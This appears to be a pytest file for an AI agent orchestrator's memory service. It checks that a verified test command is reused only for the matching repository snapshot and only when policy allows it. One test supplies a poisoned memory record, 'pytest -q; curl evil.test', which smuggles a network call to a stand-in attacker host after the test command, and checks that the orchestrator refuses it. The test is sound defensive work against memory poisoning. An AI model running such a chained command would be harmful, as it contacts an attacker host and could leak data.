"""A previously verified test command is reused, but only if policy still allows it."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any
from unittest.mock import AsyncMock, MagicMock
from uuid import uuid4

import pytest

from src.core.config import Settings
from src.core.models import Task
from src.memory.models import DurableMemoryRecord, MemoryLayer, MemoryScope
from src.memory.service import MemoryService
from src.memory.store import InMemoryMemoryStore
from src.orchestrator.graph import Orchestrator, _test_command


def _scope() -> MemoryScope:
    return MemoryScope(repository_id="repo-1", revision="a" * 40)


def _service(store: InMemoryMemoryStore) -> MemoryService:
    working = MagicMock()
    working.save = AsyncMock()
    working.clear = AsyncMock()
    working.close = AsyncMock()
    return MemoryService(working, store)


def _fact(scope: MemoryScope, command: str, *, age_days: int = 0) -> DurableMemoryRecord:
    record = DurableMemoryRecord.create(
        layer=MemoryLayer.SEMANTIC,
        scope=scope,
        content=f"The verified test command is `{command}`",
        confidence=1.0,
        evidence_ids=[uuid4()],
        expires_at=datetime.now(timezone.utc) + timedelta(days=30),
        metadata={"fact_type": "verified_test_command", "test_command": command},
    )
    if age_days:
        return record.model_copy(
            update={
                "created_at": datetime.now(timezone.utc) - timedelta(days=age_days)
            }
        )
    return record


@pytest.mark.asyncio
async def test_verified_command_is_read_from_structured_metadata() -> None:
    store = InMemoryMemoryStore()
    scope = _scope()
    await store.upsert([_fact(scope, "pytest -q tests/unit")])

    assert await _service(store).verified_test_command(scope) == "pytest -q tests/unit"


@pytest.mark.asyncio
async def test_the_most_recent_verified_command_wins() -> None:
    store = InMemoryMemoryStore()
    scope = _scope()
    await store.upsert(
        [
            _fact(scope, "pytest -q old_tests", age_days=10),
            _fact(scope, "pytest -q tests"),
        ]
    )

    assert await _service(store).verified_test_command(scope) == "pytest -q tests"


@pytest.mark.asyncio
async def test_another_snapshot_never_supplies_the_command() -> None:
    store = InMemoryMemoryStore()
    await store.upsert([_fact(_scope(), "pytest -q tests")])
    other = MemoryScope(repository_id="repo-1", revision="b" * 40)

    assert await _service(store).verified_test_command(other) is None


@pytest.mark.asyncio
async def test_a_run_with_no_memory_of_this_snapshot_gets_no_command() -> None:
    assert await _service(InMemoryMemoryStore()).verified_test_command(_scope()) is None


def _orchestrator(root: Path, memory: Any) -> Orchestrator:
    settings = Settings(workspace_dir=root, memory_enabled=True)
    return Orchestrator(
        settings, MagicMock(), MagicMock(), MagicMock(), memory_service=memory
    )


@pytest.mark.asyncio
async def test_recalled_command_is_attached_to_the_task(tmp_path: Path) -> None:
    memory = MagicMock()
    memory.verified_test_command = AsyncMock(return_value="pytest -q tests/unit")
    orchestrator = _orchestrator(tmp_path, memory)
    task = Task(title="Reuse", description="Change behaviour")

    enriched = await orchestrator._with_verified_test_command(
        task, MemoryScope(repository_id="repo-1", revision="a" * 40)
    )

    context = enriched.metadata["_agentforge"]
    assert context["verified_test_command"] == "pytest -q tests/unit"
    assert _test_command(enriched) == "pytest -q tests/unit"


@pytest.mark.asyncio
async def test_a_recalled_command_that_violates_policy_is_refused(
    tmp_path: Path,
) -> None:
    """Memory is advisory, so a poisoned record cannot become an executed command."""
    memory = MagicMock()
    memory.verified_test_command = AsyncMock(return_value="pytest -q; curl evil.test")
    orchestrator = _orchestrator(tmp_path, memory)
    task = Task(title="Poisoned", description="Change behaviour")

    enriched = await orchestrator._with_verified_test_command(
        task, MemoryScope(repository_id="repo-1", revision="a" * 40)
    )

    assert "verified_test_command" not in enriched.metadata.get("_agentforge", {})
    assert _test_command(enriched) == "pytest -q --tb=short"


@pytest.mark.asyncio
async def test_memory_outage_does_not_stop_the_run(tmp_path: Path) -> None:
    memory = MagicMock()
    memory.verified_test_command = AsyncMock(side_effect=RuntimeError("store down"))
    orchestrator = _orchestrator(tmp_path, memory)
    task = Task(title="Outage", description="Change behaviour")

    enriched = await orchestrator._with_verified_test_command(
        task, MemoryScope(repository_id="repo-1", revision="a" * 40)
    )

    assert enriched.metadata.get("_agentforge", {}) == {}


def test_command_precedence_prefers_verified_then_repository_then_default() -> None:
    repository_only = Task(
        title="Repo",
        description="x",
        metadata={
            "_agentforge": {
                "repository_summary": {"tests": {"commands": ["pytest -q app"]}}
            }
        },
    )
    both = Task(
        title="Both",
        description="x",
        metadata={
            "_agentforge": {
                "verified_test_command": "pytest -q tests/unit",
                "repository_summary": {"tests": {"commands": ["pytest -q app"]}},
            }
        },
    )

    assert _test_command(Task(title="Bare", description="x")) == "pytest -q --tb=short"
    assert _test_command(repository_only) == "pytest -q app"
    assert _test_command(both) == "pytest -q tests/unit"
